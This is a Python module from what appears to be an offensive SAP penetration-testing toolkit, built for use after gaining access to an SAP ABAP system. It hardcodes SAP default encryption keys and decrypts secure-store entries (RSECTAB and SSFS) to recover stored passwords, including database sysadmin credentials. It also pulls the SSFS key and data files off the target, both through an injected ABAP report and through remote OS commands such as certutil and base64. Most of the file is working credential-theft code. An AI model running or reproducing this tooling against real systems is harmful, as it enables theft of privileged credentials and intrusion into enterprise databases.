"""
sapmap_secstore.py – SAP ABAP Secure Store (RSECTAB) reader and decryptor.

After gaining access to an SAP ABAP system, reads the RSECTAB table via
RFC_READ_TABLE and decrypts each row using the 3DES-based scheme described
in the ERPScan research "All your SAP passwords belong to us" (2014).

Algorithm (Python 3 port of the original Python 2.7 / pyDes implementation):

  Step 1 — decrypt ciphertext with default key (keydef)   → data_pass1
  Step 2 — extract SID and instance number from data_pass1
           derive keyprime = XOR keydef bytes with MD5(SID+instno) nibbles
  Step 3 — decrypt first 136 bytes of data_pass1 with keyprime → data_pass2
  Step 4 — extract password from data_pass2[2 : 2+pass_len]

The "triple-DES" is a manual 3-pass scheme (NOT standard EDE 3DES):
  pass 1: DES-CBC decrypt  with key[16:24]
  pass 2: DES-CBC encrypt  with key[8:16]
  pass 3: DES-CBC decrypt  with key[0:8]
  IV = 8 null bytes for every pass.

Requires pycryptodome:  pip install pycryptodome
"""

import datetime
import hashlib
import json
import os
import re
import traceback

try:
    from Crypto.Cipher import DES as _CryptoDES
    _HAVE_CRYPTO = True
except ImportError:
    _HAVE_CRYPTO = False

import sapmap_rfc
from sapmap_models import Credentials, RFCConnection
from sapmap_models import is_http_like, is_rfc_like, is_wsrfc
from sapmap_errors import format_rfc_exception

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# Default 24-byte 3DES key hardcoded in SAP installations (all systems share
# this key unless the admin has configured an individual key).
DEFAULT_KEY_HEX = "b1e09244ec19eb3401dfc846ab225820c71bc376581eb3e4"

# Hardcoded KEK (Key Encryption Key) used to decrypt SSFS_<SID>.KEY files
# that use the encrypted format (187 bytes).  Embedded in all SAP rsecssfx
# binaries — same on every installation.
_SSFS_KEK_HEX = "9f60a6dd7e157d070cc357909aa290e9360eee472fda4772"

# RSECTAB.DATA is RAW(184) = 184 bytes = 368 hex chars
_DATA_LEN_BYTES = 184

# SSFS key file sizes
_SSFS_KEY_PLAIN_SIZE = 92    # SAPSSFSKey   — key at offset 12, 24 bytes
_SSFS_KEY_ENC_SIZE   = 187   # SAPSSFSKeyE  — encrypted key at offset 130, 57 bytes


# ---------------------------------------------------------------------------
# Internal crypto helpers
# ---------------------------------------------------------------------------

def _require_crypto():
    if not _HAVE_CRYPTO:
        raise RuntimeError(
            "pycryptodome is required for SecStore decryption. "
            "Install with:  pip install pycryptodome"
        )


def _des_ecb_encrypt(key8: bytes, block8: bytes) -> bytes:
    """Single DES ECB encrypt of one 8-byte block."""
    c = _CryptoDES.new(key8, _CryptoDES.MODE_ECB)
    return c.encrypt(block8)


def _des3_manual(key24: bytes, data: bytes) -> bytes:
    """
    RSECTAB decryption uses standard DES-CBC (NOT SAP's RSECCipher).
    Manual 3-pass: decrypt key[16:24], encrypt key[8:16], decrypt key[0:8].
    IV = 8 null bytes for each pass.
    """
    iv = b"\x00" * 8

    c1 = _CryptoDES.new(key24[16:24], _CryptoDES.MODE_CBC, iv)
    d = c1.decrypt(data)

    c2 = _CryptoDES.new(key24[8:16], _CryptoDES.MODE_CBC, iv)
    d = c2.encrypt(d)

    c3 = _CryptoDES.new(key24[:8], _CryptoDES.MODE_CBC, iv)
    d = c3.decrypt(d)
    return d


def _derive_keyprime(keydef: bytes, data_pass1: bytes) -> bytes:
    """
    Derive the per-system keyprime by XOR-ing specific bytes of keydef with
    nibbles of MD5(SID + instance_number) embedded at the end of data_pass1.
    Mirrors the keyprime[] array manipulation in the original Python 2.7 script.
    """
    sid    = data_pass1[-44:-41]   # 3 bytes
    instno = data_pass1[-41:-31]   # 10 bytes

    h = hashlib.md5()
    h.update(sid + instno)
    m = h.digest()                 # 16 bytes

    kp = bytearray(keydef)
    kp[1]  ^= m[0] & 0xF0
    kp[6]  ^= m[0] & 0x0F
    kp[7]  ^= m[3] & 0xF0
    kp[10] ^= m[1] & 0xF0
    kp[13] ^= m[1] & 0x0F
    kp[16] ^= m[4] & 0x0F
    kp[19] ^= m[2] & 0xF0
    kp[20] ^= m[2] & 0x0F
    return bytes(kp)


# ---------------------------------------------------------------------------
# SSFS key file extraction
# ---------------------------------------------------------------------------

def extract_ssfs_key(key_file_bytes: bytes) -> bytes:
    """Extract the 24-byte SSFS master key from a SSFS_<SID>.KEY file.

    Two formats exist:
      - Plaintext  (92 bytes):  key at offset 12, 24 raw bytes
      - Encrypted (187 bytes):  encrypted key at offset 130, 57 bytes,
                                 decrypted with the hardcoded KEK

    Returns the 24-byte key, or raises ValueError on failure.
    """
    _require_crypto()

    preamble = key_file_bytes[:11]
    if preamble != b"RSecSSFsKey":
        raise ValueError(
            f"Not an SSFS key file (preamble: {preamble!r}, expected b'RSecSSFsKey')"
        )

    size = len(key_file_bytes)

    # --- Plaintext format (92 bytes) ---
    if size == _SSFS_KEY_PLAIN_SIZE:
        key = key_file_bytes[12:36]
        if len(key) != 24:
            raise ValueError(f"Plaintext key truncated: {len(key)} bytes")
        print(f"[*] SSFS key file: plaintext format ({size} bytes)")
        return key

    # --- Encrypted format (187 bytes) ---
    if size == _SSFS_KEY_ENC_SIZE:
        return _decrypt_ssfs_key_enc(key_file_bytes)

    # Unknown size — try to detect
    if size > _SSFS_KEY_ENC_SIZE:
        print(f"[*] SSFS key file: oversized ({size} bytes), trying encrypted format")
        return _decrypt_ssfs_key_enc(key_file_bytes)

    raise ValueError(f"Unknown SSFS key file size: {size} bytes")


def _decrypt_ssfs_key_enc(key_file_bytes: bytes) -> bytes:
    """Decrypt the encrypted SSFS key using the hardcoded KEK.

    Uses SAP's RSECCipher (NOT standard DES) — the same proprietary cipher
    used for all SSFS operations.  The pysap rsec_decrypt_key function
    handles the 57-byte encrypted key blob including the partial-block
    CBC carry for the last byte.
    """
    from sap_rsec_cipher import rsec_decrypt_key
    key_enc = key_file_bytes[130:]
    if len(key_enc) < 57:
        raise ValueError(f"Encrypted key too short: {len(key_enc)} bytes (need 57)")

    key = rsec_decrypt_key(key_enc)
    if len(key) != 24:
        raise ValueError(f"Decrypted key wrong size: {len(key)} bytes (expected 24)")

    print(f"[*] SSFS key file: encrypted format ({len(key_file_bytes)} bytes), "
          f"decrypted to {len(key)}-byte key")
    return key


# ---------------------------------------------------------------------------
# SSFS DAT file parsing
# ---------------------------------------------------------------------------

def parse_ssfs_dat(dat_file_bytes: bytes, ssfs_key: bytes = None,
                   with_flags: bool = False) -> list:
    """Parse an SSFS_<SID>.DAT file and return decrypted records.

    Record structure (from pysap SAPSSFS.py):
      Record header (24 bytes):
        bytes  0-11: preamble "RSecSSFsData"
        bytes 12-15: total record length (4 bytes, big-endian)
        byte  16:    type (1 = supported)
        bytes 17-23: filler
      Data header (152 bytes):
        bytes 24-87:   key_name / IDENT (64 bytes, space-padded)
        bytes 88-95:   timestamp
        bytes 96-119:  user (24 bytes)
        bytes 120-143: host (24 bytes)
        byte  144:     is_deleted
        byte  145:     is_stored_as_plaintext
        byte  146:     is_binary_data
        bytes 147-155: filler
        bytes 156-175: HMAC-SHA1 (20 bytes)
      Data payload (variable):
        bytes 176+:  encrypted data (length = total_length - 176)

    If ssfs_key is provided, each record's data payload is decrypted with it.
    Returns list of (ident, data_hex) tuples where data_hex is the encrypted
    (or decrypted) payload as hex.

    ``with_flags``: when True, returns 3-tuples (ident, data_hex,
    is_plaintext) so callers can distinguish plaintext records (whose
    payload is the raw value, no decryption needed) from encrypted ones.
    Used by :func:`extract_sybase_kernel_creds` and other DB_CONNECT
    consumers where the username records are stored plaintext but the
    passwords are encrypted (issue #26 follow-up).
    """
    _REC_PREAMBLE = b"RSecSSFsData"
    _REC_HEADER_LEN = 176
    _MIN_REC_SIZE = _REC_HEADER_LEN

    if len(dat_file_bytes) < 24:
        print(f"[-] SSFS DAT file too small: {len(dat_file_bytes)} bytes")
        return []

    records = []
    # Scan for record preambles — this is robust against unknown file headers
    pos = 0
    while pos + _MIN_REC_SIZE <= len(dat_file_bytes):
        # Find next record preamble
        idx = dat_file_bytes.find(_REC_PREAMBLE, pos)
        if idx < 0:
            break
        pos = idx

        if pos + _MIN_REC_SIZE > len(dat_file_bytes):
            break

        # Parse record length at offset 12 (4 bytes big-endian)
        rec_len = int.from_bytes(dat_file_bytes[pos + 12:pos + 16], "big")
        if rec_len < _REC_HEADER_LEN or rec_len > 0x18150:
            pos += 12  # skip this preamble occurrence, try next
            continue

        if pos + rec_len > len(dat_file_bytes):
            break

        # Record type at offset 16
        rec_type = dat_file_bytes[pos + 16]

        # Key name (IDENT) at offset 24, 64 bytes, space-padded
        ident_raw = dat_file_bytes[pos + 24:pos + 88]
        ident = ident_raw.rstrip(b" \x00").decode("ascii", errors="replace").strip()

        # Flags
        is_deleted    = dat_file_bytes[pos + 144]
        is_plaintext  = dat_file_bytes[pos + 145]

        # Data payload
        data_start = pos + _REC_HEADER_LEN
        data_len   = rec_len - _REC_HEADER_LEN
        data_bytes = dat_file_bytes[data_start:data_start + data_len]

        if ident and not is_deleted and data_len > 0:
            # Decrypt with SSFS key if provided and data is encrypted.
            # SSFS uses RSECCipher (NOT standard DES) for record encryption.
            if ssfs_key and not is_plaintext and data_len >= 8 and data_len % 8 == 0:
                try:
                    from sap_rsec_cipher import rsec_decrypt
                    data_bytes = rsec_decrypt(data_bytes, ssfs_key)
                except Exception:
                    pass  # leave as encrypted
            if with_flags:
                records.append((ident, data_bytes.hex().upper(),
                                bool(is_plaintext)))
            else:
                records.append((ident, data_bytes.hex().upper()))

        pos += rec_len  # advance to next record

    print(f"[*] SSFS DAT: parsed {len(records)} records from {len(dat_file_bytes)} bytes")
    return records


# ---------------------------------------------------------------------------
# SSFS DB_CONNECT credential extraction (issue #26 follow-up)
#
# SAP-on-Sybase stores the DB credentials the SAP kernel uses in the same
# SSFS_<SID>.DAT store, under four well-known idents:
#
#   DB_CONNECT/DEFAULT_DB_USER      Plaintext — ABAP schema owner ("SAPSR3")
#   DB_CONNECT/DEFAULT_DB_PASSWORD  Encrypted — SAPSR3's password
#   DB_CONNECT/SYB/SADB_USER        Plaintext — Sybase sysadmin login ("sapsa")
#   DB_CONNECT/SYB/SADB_PASSWORD    Encrypted — that login's password
#
# The SYB/SADB_* pair is the actual `<sid>adm` → Sybase SSO — the analogue
# of hdbuserstore's DEFAULT key for HANA, xuser for MaxDB, and OPS$ for
# Oracle.  Extracting them lets the GW SAPXPG Sybase writer skip the
# operator-supplied db_password argument entirely.  Mechanism references:
#   SAP Note 1643080  (DB connect info for Sybase ASE)
#   SAP KBA 2584472   (R3trans / DEFAULT_DB_USER credentials in SSFS)
# ---------------------------------------------------------------------------

# Ident constants — one string, one place.
_SSFS_SYB_SADB_USER      = "DB_CONNECT/SYB/SADB_USER"
_SSFS_SYB_SADB_PASSWORD  = "DB_CONNECT/SYB/SADB_PASSWORD"
_SSFS_DEFAULT_DB_USER    = "DB_CONNECT/DEFAULT_DB_USER"
_SSFS_DEFAULT_DB_PWD     = "DB_CONNECT/DEFAULT_DB_PASSWORD"


def _decode_ssfs_plaintext_value(payload: bytes) -> str:
    """Decode the raw payload of a plaintext SSFS record into its string value.

    Plaintext SSFS records store the value directly in the payload — no
    length prefix, no padding metadata; the whole `rec_len - 176` byte
    slice IS the value.  We strip trailing NUL / space fillers a few
    tools add and decode as ASCII (SSFS keys and DB user names are pure
    ASCII by convention).
    """
    if not payload:
        return ""
    value = payload.rstrip(b"\x00 \t\r\n")
    return value.decode("ascii", errors="replace")


def _decode_ssfs_encrypted_value(payload: bytes) -> str:
    """Decode a POST-decryption SSFS record payload into its string value.

    Structure verified against decrypted DB_CONNECT/SYB/SADB_PASSWORD from a
    live NPL 7.5x kernel (issue #26 SSO chain):

        [ 0 ..  7]  8-byte header (session-specific salt-shaped bytes)
        [ 8 .. 11]  val_len — big-endian uint32
        [12 .. 31]  20 bytes — keyless SHA1 over preamble+length+value+padding,
                               the hash field itself excluded (see
                               _ssfs_payload_valid; matches pysap
                               SAPSSFSDecryptedPayload.valid — NOT an HMAC)
        [32 .. 32 + val_len]  the actual value (ASCII)
        [32 + val_len ..]  block padding

    The 20-byte SHA1 + 8-byte header prefix is common to every encrypted
    SSFS value record (RSECTAB entries have a different envelope handled
    by the existing decrypt_entry chain, so those stay on their own path).
    """
    if len(payload) < 12:
        return ""
    try:
        val_len = int.from_bytes(payload[8:12], "big")
    except Exception:
        return ""
    # Sanity: passwords are short (< 256 bytes) and never negative.
    if val_len <= 0 or val_len > 512:
        return ""
    if len(payload) < 32 + val_len:
        return ""
    return _decode_ssfs_plaintext_value(payload[32:32 + val_len])


def _ssfs_payload_valid(payload: bytes) -> bool:
    """True if a DECRYPTED SSFS record payload passes its embedded SHA1
    integrity check — the definitive signal that the SSFS key decrypted this
    record correctly.  A wrong SSFS key (e.g. the SAP default on a system that
    does not actually use it) yields a mismatching hash, so this lets callers
    reject a garbage recovered value instead of trusting it silently (#233).

    Layout (pysap ``SAPSSFSDecryptedPayload``):
        [ 0 ..  7]  preamble
        [ 8 .. 11]  length (big-endian uint32)
        [12 .. 31]  SHA1 hash (20 bytes) — excluded from its own input
        [32 .. 32+length]  value
        [32+length ..]     padding
    The stored hash equals ``SHA1(payload[0:12] + payload[32:])`` — i.e. every
    byte except the 20-byte hash field itself (keyless SHA1, not HMAC).
    """
    if len(payload) < 32:
        return False
    try:
        import hashlib
        return hashlib.sha1(payload[0:12] + payload[32:]).digest() == payload[12:32]
    except Exception:
        return False


def _select_ssfs_key(key_bytes, node_sid: str = ""):
    """Choose the SSFS master key.  Returns ``(key_bytes, source, used_default)``.

    The individual key from the ``SSFS_<SID>.KEY`` file when it is present and
    parseable; otherwise the well-known SAP default 3DES key — used both when
    the key file is MISSING and when it is present but ``extract_ssfs_key``
    raises (issue #233).  ``used_default`` lets callers gate a *guessed* default
    key with the record integrity check while leaving a trusted individual key
    alone.
    """
    if key_bytes:
        try:
            return (extract_ssfs_key(key_bytes),
                    "individual (SSFS_<SID>.KEY)", False)
        except Exception as e:
            print(f"[-] SecStore {node_sid}: could not extract SSFS key "
                  f"({format_rfc_exception(e)}) — falling back to SAP default")
    return (bytes.fromhex(DEFAULT_KEY_HEX),
            "SAP default (no usable SSFS_<SID>.KEY)", True)


def _recover_rsectab_key_from_ssfs(ssfs_records, default_key_hex: str,
                                   used_default: bool,
                                   node_sid: str = ""):
    """Scan parsed SSFS records for the ``SECSTORE_DB/KEY/...`` individual
    RSECTAB key.  Returns ``(key_hex, adopted)`` — ``default_key_hex`` + False
    when nothing is adopted.

    Integrity policy (issue #233): when the SSFS key was the GUESSED SAP default
    (``used_default``), a record must pass its embedded SHA1 integrity check
    (:func:`_ssfs_payload_valid`) before we trust the key it carries — a wrong
    default decrypts to garbage, so we skip it (``continue``) and keep the
    default RSECTAB key.  When the key came from the system's own ``.KEY`` file
    there is no wrong-key risk, so prior behaviour is preserved (adopt), only
    warning if the hash unexpectedly fails.
    """
    for ident, data_hex in ssfs_records or []:
        if not ident.startswith("SECSTORE_DB/KEY/"):
            continue
        raw = bytes.fromhex(data_hex)
        valid = _ssfs_payload_valid(raw)
        if not valid and used_default:
            print(f"[!] SecStore {node_sid}: SSFS record '{ident}' failed its "
                  f"integrity check with the SAP default SSFS key — not "
                  f"adopting it, keeping the default RSECTAB key (this "
                  f"no-key-file system may not use the default SSFS key).")
            continue
        if not valid:
            print(f"[!] SecStore {node_sid}: SSFS record '{ident}' failed its "
                  f"integrity check under the individual SSFS key (unexpected) "
                  f"— adopting anyway to preserve prior behaviour.")
        if len(raw) >= 57:
            key_hex = raw[33:57].hex()
            print(f"[+] SecStore {node_sid}: found RSECTAB individual key in "
                  f"SSFS record '{ident}' (integrity "
                  f"{'OK' if valid else 'FAILED'})")
            if key_hex != default_key_hex:
                print(f"[+] SecStore {node_sid}: key differs from default")
            return key_hex, True
    return default_key_hex, False


def extract_sybase_kernel_creds(dat_file_bytes: bytes,
                                 ssfs_key: bytes = None) -> dict:
    """Extract the Sybase / DEFAULT DB credentials the SAP kernel uses.

    Returns a dict:
        {
          "sapsa_user":        str  — Sybase sysadmin login,     or "" if absent
          "sapsa_password":    str  — Sybase sysadmin password,  or "" if not
                                       decryptable (ssfs_key missing on this
                                       system)
          "sapsr3_user":       str  — ABAP schema owner,          or ""
          "sapsr3_password":   str  — ABAP schema owner password, or ""
          "encrypted_missing_key": bool — True when password records exist
                                       but no ssfs_key was available (the
                                       "no SSFS_<SID>.KEY file on disk" case
                                       — SAPMAP falls back to no decryption,
                                       and the caller can react)
          "source":            str  — free-form provenance string, for the
                                       finding surfaced to the operator
        }

    Plaintext user records surface even without ``ssfs_key``.  Encrypted
    password records need the SSFS master key — if it's absent we still
    return the users we found so the operator at least knows which login
    to try, plus ``encrypted_missing_key=True`` for the writer to log.
    """
    result = {
        "sapsa_user":     "",
        "sapsa_password": "",
        "sapsr3_user":    "",
        "sapsr3_password": "",
        "encrypted_missing_key": False,
        "source":         "SSFS DB_CONNECT/*",
    }
    if not dat_file_bytes:
        return result

    # On systems with no SSFS_<SID>.KEY file on disk (e.g. the NPL Developer
    # Edition VM) the SAP kernel falls back to a well-known default 3DES key
    # — the same DEFAULT_KEY_HEX SAPMAP already carries for RSECTAB entry
    # decryption.  Verified live: this key does decrypt the SSFS record
    # envelopes when no per-system key file exists, revealing the sapsa /
    # SAPSR3 credential values.  So when the caller passed no ssfs_key we
    # opportunistically try DEFAULT_KEY_HEX before giving up.
    effective_key = ssfs_key
    key_source = "individual"
    if effective_key is None:
        try:
            effective_key = bytes.fromhex(DEFAULT_KEY_HEX)
            key_source = "SAP default (no SSFS_<SID>.KEY on disk)"
        except Exception:
            effective_key = None

    records = parse_ssfs_dat(dat_file_bytes, ssfs_key=effective_key,
                              with_flags=True)

    def _lookup(target_ident: str):
        for ident, data_hex, is_plaintext in records:
            if ident == target_ident:
                return bytes.fromhex(data_hex), is_plaintext
        return None, None

    for ident, key in (
            (_SSFS_SYB_SADB_USER,     "sapsa_user"),
            (_SSFS_DEFAULT_DB_USER,   "sapsr3_user"),
    ):
        payload, is_plain = _lookup(ident)
        if payload is not None and is_plain:
            result[key] = _decode_ssfs_plaintext_value(payload)

    any_encrypted_seen = False
    any_encrypted_decoded = False
    for ident, key in (
            (_SSFS_SYB_SADB_PASSWORD,  "sapsa_password"),
            (_SSFS_DEFAULT_DB_PWD,     "sapsr3_password"),
    ):
        payload, is_plain = _lookup(ident)
        if payload is None:
            continue
        if is_plain:
            # Extraordinarily rare, but honour the flag.
            result[key] = _decode_ssfs_plaintext_value(payload)
            continue
        any_encrypted_seen = True
        # Encrypted: parse_ssfs_dat has already run RSECCipher on the payload
        # with `effective_key` (individual or default); now peel off the
        # 8-byte header + 4-byte val_len + 20-byte HMAC prefix to get the
        # actual value.
        if effective_key is not None:
            decoded = _decode_ssfs_encrypted_value(payload)
            if decoded:
                result[key] = decoded
                any_encrypted_decoded = True

    if any_encrypted_seen and not any_encrypted_decoded and ssfs_key is None:
        # Default-key fallback didn't get us a readable value — flag the
        # caller so it can log clearly and suggest supplying the per-system
        # SSFS master key.
        result["encrypted_missing_key"] = True
    elif any_encrypted_decoded and key_source != "individual":
        result["source"] = f"SSFS DB_CONNECT/* ({key_source})"

    return result


# ---------------------------------------------------------------------------
# ABAP program to read SSFS files from the OS filesystem
# ---------------------------------------------------------------------------

# Reads both KEY and DAT files via OPEN DATASET, base64-encodes them,
# and outputs in chunked lines that fit the WRITES ZEILE width limit.
# Uses SSFC_BASE64_ENCODE (classic FM syntax, works on all kernels).
# Tries two common SSFS paths: /usr/sap/<SID>/SYS/... and /sapmnt/<SID>/...
# Reads each file, base64-encodes it, and outputs in 200-char chunked lines.
_ABAP_READ_SSFS_FILES = [
    "REPORT ZSECSSFS LINE-SIZE 500.",
    "DATA FPATH TYPE STRING.",
    "DATA XSTR TYPE XSTRING.",
    "DATA B64 TYPE STRING.",
    "DATA CHUNK(200) TYPE C.",
    "DATA OFF TYPE I.",
    "DATA CLEN TYPE I.",
    "DATA REMAIN TYPE I.",
    "DATA SID3(3) TYPE C.",
    "DATA FOUND TYPE C.",
    "SID3 = SY-SYSID.",
    "* --- KEY file (try two paths) ---",
    "CLEAR FOUND.",
    "CONCATENATE '/usr/sap/' SID3",
    "  '/SYS/global/security/rsecssfs/key/SSFS_'",
    "  SID3 '.KEY' INTO FPATH.",
    "OPEN DATASET FPATH FOR INPUT IN BINARY MODE.",
    "IF SY-SUBRC <> 0.",
    "  CONCATENATE '/sapmnt/' SID3",
    "    '/global/security/rsecssfs/key/SSFS_'",
    "    SID3 '.KEY' INTO FPATH.",
    "  OPEN DATASET FPATH FOR INPUT IN BINARY MODE.",
    "ENDIF.",
    "IF SY-SUBRC = 0.",
    "  READ DATASET FPATH INTO XSTR.",
    "  CLOSE DATASET FPATH.",
    "  CALL FUNCTION 'SSFC_BASE64_ENCODE'",
    "    EXPORTING BINDATA = XSTR",
    "    IMPORTING B64DATA = B64",
    "    EXCEPTIONS OTHERS = 1.",
    "  IF SY-SUBRC = 0.",
    "    CLEN = STRLEN( B64 ).",
    "    WRITE: / '~~~KEYLEN', CLEN.",
    "    OFF = 0.",
    "    WHILE OFF < CLEN.",
    "      REMAIN = CLEN - OFF.",
    "      IF REMAIN > 200. REMAIN = 200. ENDIF.",
    "      CHUNK = B64+OFF(REMAIN).",
    "      WRITE: / '~~~K', CHUNK.",
    "      OFF = OFF + 200.",
    "    ENDWHILE.",
    "    FOUND = 'X'.",
    "  ENDIF.",
    "ENDIF.",
    "IF FOUND <> 'X'.",
    "  WRITE: / '~~~KEYERR NOTFOUND'.",
    "ENDIF.",
    "CLEAR XSTR. CLEAR B64.",
    "* --- DAT file (try two paths) ---",
    "CLEAR FOUND.",
    "CONCATENATE '/usr/sap/' SID3",
    "  '/SYS/global/security/rsecssfs/data/SSFS_'",
    "  SID3 '.DAT' INTO FPATH.",
    "OPEN DATASET FPATH FOR INPUT IN BINARY MODE.",
    "IF SY-SUBRC <> 0.",
    "  CONCATENATE '/sapmnt/' SID3",
    "    '/global/security/rsecssfs/data/SSFS_'",
    "    SID3 '.DAT' INTO FPATH.",
    "  OPEN DATASET FPATH FOR INPUT IN BINARY MODE.",
    "ENDIF.",
    "IF SY-SUBRC = 0.",
    "  READ DATASET FPATH INTO XSTR.",
    "  CLOSE DATASET FPATH.",
    "  CALL FUNCTION 'SSFC_BASE64_ENCODE'",
    "    EXPORTING BINDATA = XSTR",
    "    IMPORTING B64DATA = B64",
    "    EXCEPTIONS OTHERS = 1.",
    "  IF SY-SUBRC = 0.",
    "    CLEN = STRLEN( B64 ).",
    "    WRITE: / '~~~DATLEN', CLEN.",
    "    OFF = 0.",
    "    WHILE OFF < CLEN.",
    "      REMAIN = CLEN - OFF.",
    "      IF REMAIN > 200. REMAIN = 200. ENDIF.",
    "      CHUNK = B64+OFF(REMAIN).",
    "      WRITE: / '~~~D', CHUNK.",
    "      OFF = OFF + 200.",
    "    ENDWHILE.",
    "    FOUND = 'X'.",
    "  ENDIF.",
    "ENDIF.",
    "IF FOUND <> 'X'.",
    "  WRITE: / '~~~DATERR NOTFOUND'.",
    "ENDIF.",
]


def _read_ssfs_files_via_abap(node, creds,
                               soap_session=None) -> tuple:
    """Read SSFS KEY and DAT files from the SAP OS via ABAP install-and-run.

    Returns (key_bytes, dat_bytes, fm_name).  key_bytes / dat_bytes may
    be None if not available.  ``fm_name`` is the RFC function module
    that actually ran on the target — one of ``RFC_ABAP_INSTALL_AND_RUN``
    (classic) or ``/SAPDS/RFC_ABAP_INSTALL_RUN`` (SAP Data Services
    variant used when the classic FM is not RFC-exposed on hardened
    kernels).  ``None`` if neither FM was available.

    Phase 3b: when ``soap_session`` is supplied, routes the ABAP
    OPEN DATASET program over SOAP-RFC instead of pyrfc → eliminates
    the 60s pyrfc-on-3340 timeout on firewalled HTTP-only targets.
    """
    import base64

    try:
        if soap_session is not None:
            res = soap_session.install_and_run(
                _ABAP_READ_SSFS_FILES, "ZSECSSFS")
        else:
            with sapmap_rfc._get_connection(node, creds) as conn:
                res = sapmap_rfc._run_abap_program(
                    conn, _ABAP_READ_SSFS_FILES, "ZSECSSFS")

        fm_name = res.get("fm_name")

        if not res.get("success"):
            client_label = creds.client if creds else "?"
            print(f"[-] {node.sid} client {client_label}: "
                  f"SSFS file read failed: {res.get('error')}")
            return None, None, fm_name

        output = res.get("output", [])
        key_b64_parts = []
        dat_b64_parts = []

        for line in output:
            if line.startswith("~~~KEYERR"):
                err = line.split(None, 1)[1] if " " in line else line
                print(f"[*] SSFS KEY file not accessible: {err}")
            elif line.startswith("~~~KEYLEN"):
                klen = line.split(None, 1)[1].strip() if " " in line else "?"
                print(f"[*] SSFS KEY file: {klen} base64 chars")
            elif line.startswith("~~~K"):
                key_b64_parts.append(line[4:].strip())
            elif line.startswith("~~~DATERR"):
                err = line.split(None, 1)[1] if " " in line else line
                print(f"[*] SSFS DAT file not accessible: {err}")
            elif line.startswith("~~~DATLEN"):
                dlen = line.split(None, 1)[1].strip() if " " in line else "?"
                print(f"[*] SSFS DAT file: {dlen} base64 chars")
            elif line.startswith("~~~D"):
                dat_b64_parts.append(line[4:].strip())

        key_bytes = None
        dat_bytes = None

        if key_b64_parts:
            try:
                key_bytes = base64.b64decode("".join(key_b64_parts))
                print(f"[+] SSFS KEY: {len(key_bytes)} bytes read from OS")
            except Exception as e:
                print(f"[-] SSFS KEY base64 decode failed: {format_rfc_exception(e)}")

        if dat_b64_parts:
            try:
                dat_bytes = base64.b64decode("".join(dat_b64_parts))
                print(f"[+] SSFS DAT: {len(dat_bytes)} bytes read from OS")
            except Exception as e:
                print(f"[-] SSFS DAT base64 decode failed: {format_rfc_exception(e)}")

        return key_bytes, dat_bytes, fm_name

    except Exception as e:
        print(f"[-] SSFS file read error: {format_rfc_exception(e)}")
        return None, None, None


def _read_ssfs_files_via_sxpg(node, creds, soap_route=None) -> tuple:
    """Read SSFS KEY and DAT files via SXPG OS commands (no ABAP exec needed).

    Fallback when RFC_ABAP_INSTALL_AND_RUN is blocked by SCC4.  Uses
    execute_local_command() which creates a loopback TCP/IP destination
    and calls SXPG_STEP_XPG_START to run base64-encoding OS commands.

    Windows: certutil -encode <file> <tmpfile> && type <tmpfile>
    Linux:   base64 <file>

    Phase 3b: when ``soap_route`` is supplied, routes the SXPG calls
    through execute_os_command (which dispatches to SOAP-RFC when the
    gateway port is unreachable) instead of raw pyrfc.  The
    create_tcpip_destination path that hangs on 3340 is bypassed
    entirely on HTTP-only targets.

    Returns (key_bytes, dat_bytes) — either or both may be None.
    """
    import base64

    sid = node.sid
    is_windows = (node.os_type or "").lower() in ("windows", "win", "nt")

    # SSFS file paths to try
    if is_windows:
        # Use SAP environment variables — they always point to the correct paths
        # regardless of drive letter (C:, P:, ...) or UNC share (\\host\sapmnt\...).
        # The variables RSEC_SSFS_KEYPATH / RSEC_SSFS_DATAPATH are set by SAP
        # at process startup.  cmd.exe expands them when certutil is invoked.
        key_paths = [
            f"%RSEC_SSFS_KEYPATH%\\SSFS_{sid}.KEY",
            # Fallback: classic C:\usr\sap layout (older SAP installations)
            f"C:\\usr\\sap\\{sid}\\SYS\\global\\security\\rsecssfs\\key\\SSFS_{sid}.KEY",
        ]
        dat_paths = [
            f"%RSEC_SSFS_DATAPATH%\\SSFS_{sid}.DAT",
            f"C:\\usr\\sap\\{sid}\\SYS\\global\\security\\rsecssfs\\data\\SSFS_{sid}.DAT",
        ]
        # %TEMP% is expanded by cmd.exe — works for any drive/path layout
        work_dir = "%TEMP%"
    else:
        key_paths = [
            f"/usr/sap/{sid}/SYS/global/security/rsecssfs/key/SSFS_{sid}.KEY",
            f"/sapmnt/{sid}/global/security/rsecssfs/key/SSFS_{sid}.KEY",
        ]
        dat_paths = [
            f"/usr/sap/{sid}/SYS/global/security/rsecssfs/data/SSFS_{sid}.DAT",
            f"/sapmnt/{sid}/global/security/rsecssfs/data/SSFS_{sid}.DAT",
        ]
        work_dir = None  # not needed for Linux

    def _read_file_via_sxpg(file_paths, label):
        """Read a single file via SXPG, trying multiple paths."""
        for fpath in file_paths:
            if is_windows:
                tmp = f"{work_dir}\\ssfs_tmp.b64"
                cmd = "cmd"
                params = f'/c certutil -encode "{fpath}" "{tmp}" && type "{tmp}" && del "{tmp}"'
            else:
                # Call base64 directly — do NOT wrap in /bin/sh -c "..."
                # because SXPG mangles inner quotes
                cmd = "base64"
                params = fpath

            # Route through execute_os_command — SOAP-RFC fallback
            # kicks in when soap_route is set AND gateway 33NN is
            # unreachable.  For non-firewalled targets this is the
            # same SXPG-via-pyrfc path execute_local_command was.
            import sapmap_exploit
            result = sapmap_exploit.execute_os_command(
                node, cmd, params, creds=creds,
                soap_route=soap_route, prefer="sxpg")
            if not result.get("success") or not result.get("output"):
                continue

            # Extract base64 from output
            b64_lines = []
            for line in result["output"]:
                clean = line.strip()
                if clean.startswith("-----"):
                    continue  # certutil header/footer
                if "CertUtil" in clean or "Input Length" in clean or "Output Length" in clean:
                    continue  # certutil status messages
                b64_chars = "".join(
                    c for c in clean
                    if c in "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/="
                )
                if b64_chars:
                    b64_lines.append(b64_chars)

            b64_str = "".join(b64_lines)
            if len(b64_str) < 10:
                continue

            try:
                raw = base64.b64decode(b64_str)
                if len(raw) > 0:
                    print(f"[+] {node.sid}: SSFS {label} read via SXPG: "
                          f"{len(raw)} bytes from {fpath}")
                    return raw
            except Exception:
                continue

        return None

    print(f"[*] {node.sid}: Reading SSFS files via SXPG (OS commands)...")
    key_bytes = _read_file_via_sxpg(key_paths, "KEY")
    dat_bytes = _read_file_via_sxpg(dat_paths, "DAT")

    if not key_bytes and not dat_bytes:
        print(f"[-] {node.sid}: SXPG could not read any SSFS files")

    return key_bytes, dat_bytes


